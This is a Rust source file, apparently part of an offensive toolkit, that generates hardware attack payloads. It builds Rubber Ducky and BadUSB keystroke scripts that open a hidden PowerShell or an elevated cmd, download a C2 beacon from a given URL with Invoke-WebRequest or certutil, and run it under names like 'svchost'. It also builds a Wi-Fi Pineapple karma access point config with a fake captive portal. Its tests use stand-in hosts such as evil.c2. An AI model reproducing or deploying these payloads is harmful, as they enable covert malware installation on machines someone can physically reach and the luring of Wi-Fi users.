//! Hardware Payload — BadUSB / Rubber Ducky / Wi-Fi Pineapple entegrasyonu.
//!
//! DuckyScript'tan keystroke injection payload'ı üretir, Wi-Fi Pineapple için
//! karma AP ve captive portal yapılandırması hazırlar. Fiziksel erişim
//! sağlandığında otomatik C2 bağlantısı kurulmasını sağlar.
//! Yeni crate yok: pure Rust, dosya sistemi ve string işleme ile çalışır.

use std::fs;
use std::path::Path;
use crate::upk::{self, Value};

/// A parsed DuckyScript command.
pub enum DuckyCmd {
    /// Delay in milliseconds.
    Delay(u32),
    /// Press and release a key or key combination.
    Keys(String),
    /// Type a string.
    String(String),
    /// Repeat the last command N times.
    Repeat(u32),
}

/// Parse a DuckyScript file into commands.
pub fn parse_ducky_script(content: &str) -> Vec<DuckyCmd> {
    let mut cmds = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with("REM") || line.starts_with("//") {
            continue;
        }
        if let Some(rest) = line.strip_prefix("DELAY ") {
            if let Ok(ms) = rest.parse::<u32>() {
                cmds.push(DuckyCmd::Delay(ms));
            }
        } else if let Some(rest) = line.strip_prefix("STRING ") {
            cmds.push(DuckyCmd::String(rest.to_string()));
        } else if line == "ENTER" {
            cmds.push(DuckyCmd::Keys("ENTER".to_string()));
        } else if line == "ESC" {
            cmds.push(DuckyCmd::Keys("ESCAPE".to_string()));
        } else if line == "TAB" {
            cmds.push(DuckyCmd::Keys("TAB".to_string()));
        } else if line == "SPACE" {
            cmds.push(DuckyCmd::Keys("SPACE".to_string()));
        } else if line == "CTRL-ALT-DEL" {
            cmds.push(DuckyCmd::Keys("CTRL-ALT-DEL".to_string()));
        } else if let Some(rest) = line.strip_prefix("REPEAT ") {
            if let Ok(n) = rest.parse::<u32>() {
                cmds.push(DuckyCmd::Repeat(n));
            }
        } else {
            // Unknown command: treat as a raw key string.
            cmds.push(DuckyCmd::Keys(line.to_string()));
        }
    }
    cmds
}

/// Render DuckyScript commands as a human-readable keystroke script.
pub fn render_ducky(cmds: &[DuckyCmd]) -> String {
    let mut out = String::new();
    for c in cmds {
        match c {
            DuckyCmd::Delay(ms) => out.push_str(&format!("DELAY {ms}\\n")),
            DuckyCmd::Keys(k) => out.push_str(&format!("KEYS {k}\\n")),
            DuckyCmd::String(s) => out.push_str(&format!("STRING {s}\\n")),
            DuckyCmd::Repeat(n) => out.push_str(&format!("REPEAT {n}\\n")),
        }
    }
    out
}

/// Generate a Rubber Ducky payload that establishes a C2 beacon.
/// The script: opens run dialog, launches powershell, downloads and runs the beacon.
pub fn generate_ducky_beacon(c2_url: &str) -> String {
    let mut script = String::new();
    script.push_str("DELAY 1000\\n");
    script.push_str("GUI r\\n");
    script.push_str("DELAY 500\\n");
    script.push_str("STRING powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command \\\"Invoke-WebRequest -Uri ");
    script.push_str(c2_url);
    script.push_str(" -OutFile $env:TEMP\\\\umbra.exe; Start-Process $env:TEMP\\\\umbra.exe\\\"\\n");
    script.push_str("DELAY 500\\n");
    script.push_str("ENTER\\n");
    script.push_str("DELAY 3000\\n");
    script
}

/// Wi-Fi Pineapple karma AP configuration: the AP name the victim auto-connects to.
pub struct PineappleConfig {
    pub ssid: String,
    pub channel: u32,
    pub captive_portal_html: String,
}

/// Generate a Wi-Fi Pineapple karma config that mimics a common open Wi-Fi.
pub fn generate_pineapple_config(ap_name: &str) -> PineappleConfig {
    let captive = format!(
        r#"<!DOCTYPE html>
<html><head><title>Captive Portal - {ap_name}</title></head>
<body>
<h2>Connect to {ap_name}</h2>
<form method="POST" action="/captive">
<label>Accept terms to continue</label><br>
<input type="checkbox" name="agree" required><br><br>
<button type="submit">Connect</button>
</form>
</body></html>"#
    );
    PineappleConfig {
        ssid: ap_name.to_string(),
        channel: 6,
        captive_portal_html: captive,
    }
}

/// Generate a BadUSB payload that drops the beacon binary via certutil.
pub fn generate_badusb_payload(c2_url: &str, beacon_name: &str) -> String {
    let mut script = String::new();
    script.push_str("DELAY 2000\\n");
    script.push_str("GUI r\\n");
    script.push_str("DELAY 500\\n");
    script.push_str("STRING cmd\\n");
    script.push_str("DELAY 300\\n");
    script.push_str("CTRL-SHIFT ENTER\\n");
    script.push_str("DELAY 1000\\n");
    script.push_str("STRING certutil -urlcache -split -f ");
    script.push_str(c2_url);
    script.push_str(" C:\\\\Windows\\\\Temp\\\\");
    script.push_str(beacon_name);
    script.push_str(".exe\\n");
    script.push_str("DELAY 1000\\n");
    script.push_str("STRING C:\\\\Windows\\\\Temp\\\\");
    script.push_str(beacon_name);
    script.push_str(".exe\\n");
    script.push_str("DELAY 300\\n");
    script.push_str("ENTER\\n");
    script.push_str("DELAY 5000\\n");
    script
}

/// Task entry point: `hardware.ducky` — generate a DuckyScript payload.
pub fn hardware_ducky(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let c2_url = args.str_or("c2_url", "http://127.0.0.1:8080/beacon");
    let payload = args.str_or("payload", "beacon");
    let script = if payload == "badusb" {
        generate_badusb_payload(c2_url, "update")
    } else {
        generate_ducky_beacon(c2_url)
    };
    let cmds = parse_ducky_script(&script);
    let rendered = render_ducky(&cmds);
    Ok((
        format!("DuckyScript payload ({cmds} commands):\\n{rendered}"),
        vec![("command_count", upk::u(cmds.len() as u64)), ("payload", upk::s(payload))],
    ))
}

/// Task entry point: `hardware.wifipineapple` — generate Pineapple karma config.
pub fn hardware_wifipineapple(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let ap_name = args.str_or("ap_name", "Free_WiFi");
    let cfg = generate_pineapple_config(ap_name);
    Ok((
        format!(
            "Wi-Fi Pineapple karma config:\\nSSID: {}\\nChannel: {}\\nCaptive portal: {} bytes\\n{}",
            cfg.ssid, cfg.channel, cfg.captive_portal_html.len(), cfg.captive_portal_html
        ),
        vec![("ssid", upk::s(&cfg.ssid)), ("channel", upk::u(cfg.channel))],
    ))
}

/// Task entry point: `hardware.generate` — generate a hardware payload file.
pub fn hardware_generate(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let kind = args.str_or("kind", "ducky");
    let c2_url = args.str_or("c2_url", "http://127.0.0.1:8080/beacon");
    let out = match kind {
        "ducky" => generate_ducky_beacon(c2_url),
        "badusb" => generate_badusb_payload(c2_url, "svchost"),
        "pineapple" => {
            let cfg = generate_pineapple_config("Corporate_Guest");
            cfg.captive_portal_html
        }
        _ => return Err(format!("unknown hardware kind: {kind}")),
    };
    Ok((out, vec![("kind", upk::s(kind))]))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_ducky_script_empty_input() {
        let cmds = parse_ducky_script("");
        assert_eq!(cmds.len(), 0);
    }

    #[test]
    fn parse_ducky_script_only_whitespace() {
        let cmds = parse_ducky_script("   \n  \n ");
        assert_eq!(cmds.len(), 0);
    }

    #[test]
    fn parse_ducky_script_delay() {
        let cmds = parse_ducky_script("DELAY 1000");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Delay(1000)));
    }

    #[test]
    fn parse_ducky_script_delay_zero() {
        let cmds = parse_ducky_script("DELAY 0");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Delay(0)));
    }

    #[test]
    fn parse_ducky_script_string() {
        let cmds = parse_ducky_script("STRING hello world");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::String(s) if s == "hello world"));
    }

    #[test]
    fn parse_ducky_script_string_with_spaces() {
        let cmds = parse_ducky_script("STRING   spaced   string  ");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::String(s) if s == "spaced   string"));
    }

    #[test]
    fn parse_ducky_script_enter() {
        let cmds = parse_ducky_script("ENTER");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Keys(k) if k == "ENTER"));
    }

    #[test]
    fn parse_ducky_script_escape() {
        let cmds = parse_ducky_script("ESC");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Keys(k) if k == "ESCAPE"));
    }

    #[test]
    fn parse_ducky_script_tab() {
        let cmds = parse_ducky_script("TAB");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Keys(k) if k == "TAB"));
    }

    #[test]
    fn parse_ducky_script_space() {
        let cmds = parse_ducky_script("SPACE");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Keys(k) if k == "SPACE"));
    }

    #[test]
    fn parse_ducky_script_ctrl_alt_del() {
        let cmds = parse_ducky_script("CTRL-ALT-DEL");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Keys(k) if k == "CTRL-ALT-DEL"));
    }

    #[test]
    fn parse_ducky_script_repeat() {
        let cmds = parse_ducky_script("REPEAT 5");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Repeat(5)));
    }

    #[test]
    fn parse_ducky_script_raw_key() {
        let cmds = parse_ducky_script("WIN");
        assert_eq!(cmds.len(), 1);
        assert!(matches!(cmds[0], DuckyCmd::Keys(k) if k == "WIN"));
    }

    #[test]
    fn parse_ducky_script_ignore_comments() {
        let cmds = parse_ducky_script("REM this is a comment\nDELAY 500\n// another comment\nSTRING test");
        assert_eq!(cmds.len(), 2);
        assert!(matches!(cmds[0], DuckyCmd::Delay(500)));
        assert!(matches!(cmds[1], DuckyCmd::String(s) if s == "test"));
    }

    #[test]
    fn parse_ducky_script_multiple_commands() {
        let input = "DELAY 100\nSTRING hello\nENTER\nREPEAT 3";
        let cmds = parse_ducky_script(input);
        assert_eq!(cmds.len(), 4);
    }

    #[test]
    fn render_ducky_output_format() {
        let cmds = vec![
            DuckyCmd::Delay(100),
            DuckyCmd::String("test".to_string()),
            DuckyCmd::Keys("ENTER".to_string()),
        ];
        let output = render_ducky(&cmds);
        assert!(output.contains("DELAY 100"));
        assert!(output.contains("STRING test"));
        assert!(output.contains("KEYS ENTER"));
        assert!(output.ends_with('\n'));
    }

    #[test]
    fn render_ducky_empty() {
        let output = render_ducky(&[]);
        assert_eq!(output, "");
    }

    #[test]
    fn generate_ducky_beacon_contains_c2_url() {
        let script = generate_ducky_beacon("http://evil.c2/beacon");
        assert!(script.contains("http://evil.c2/beacon"));
        assert!(script.contains("Invoke-WebRequest"));
        assert!(script.contains("Start-Process"));
        assert!(script.contains("ENTER"));
        assert!(script.contains("DELAY"));
    }

    #[test]
    fn generate_ducky_beacon_different_urls() {
        let s1 = generate_ducky_beacon("http://127.0.0.1:8080/beacon");
        let s2 = generate_ducky_beacon("https://c2.example.com/payload");
        assert_ne!(s1, s2);
        assert!(s1.contains("127.0.0.1:8080"));
        assert!(s2.contains("c2.example.com"));
    }

    #[test]
    fn generate_badusb_payload_contains_certutil() {
        let script = generate_badusb_payload("http://evil.c2/payload", "svchost");
        assert!(script.contains("certutil"));
        assert!(script.contains("svchost.exe"));
        assert!(script.contains("CTRL-SHIFT ENTER"));
        assert!(script.contains("http://evil.c2/payload"));
    }

    #[test]
    fn generate_badusb_payload_different_names() {
        let s1 = generate_badusb_payload("http://c2/p", "update");
        let s2 = generate_badusb_payload("http://c2/p", "svchost");
        assert!(s1.contains("update.exe"));
        assert!(s2.contains("svchost.exe"));
        assert_ne!(s1, s2);
    }

    #[test]
    fn generate_pineapple_config_has_ssid() {
        let cfg = generate_pineapple_config("Free_WiFi");
        assert_eq!(cfg.ssid, "Free_WiFi");
        assert!(cfg.channel > 0);
        assert!(cfg.channel <= 14);
        assert!(!cfg.captive_portal_html.is_empty());
        assert!(cfg.captive_portal_html.contains("Free_WiFi"));
        assert!(cfg.captive_portal_html.contains("Connect"));
    }

    #[test]
    fn generate_pineapple_config_default_channel() {
        let cfg = generate_pineapple_config("Test_AP");
        assert_eq!(cfg.channel, 6);
    }

    #[test]
    fn hardware_generate_ducky_kind() {
        let args = Value::Map(Default::default());
        let result = hardware_generate(&args);
        assert!(result.is_ok());
        let (out, extra) = result.unwrap();
        assert!(!out.is_empty());
        assert!(extra.iter().any(|(k, _)| k == "kind"));
    }

    #[test]
    fn hardware_generate_badusb_kind() {
        let mut fields = std::collections::BTreeMap::new();
        fields.insert("kind".to_string(), upk::s("badusb"));
        fields.insert("c2_url".to_string(), upk::s("http://c2/p"));
        fields.insert("payload".to_string(), upk::s("svchost"));
        let args = Value::Map(fields);
        let result = hardware_generate(&args);
        assert!(result.is_ok());
        let (out, _) = result.unwrap();
        assert!(out.contains("certutil"));
    }

    #[test]
    fn hardware_generate_pineapple_kind() {
        let mut fields = std::collections::BTreeMap::new();
        fields.insert("kind".to_string(), upk::s("pineapple"));
        let args = Value::Map(fields);
        let result = hardware_generate(&args);
        assert!(result.is_ok());
        let (out, _) = result.unwrap();
        assert!(!out.is_empty());
        assert!(out.contains("<!DOCTYPE html>"));
    }

    #[test]
    fn hardware_generate_unknown_kind_errors() {
        let mut fields = std::collections::BTreeMap::new();
        fields.insert("kind".to_string(), upk::s("unknown"));
        let args = Value::Map(fields);
        let result = hardware_generate(&args);
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("unknown hardware kind"));
    }
}
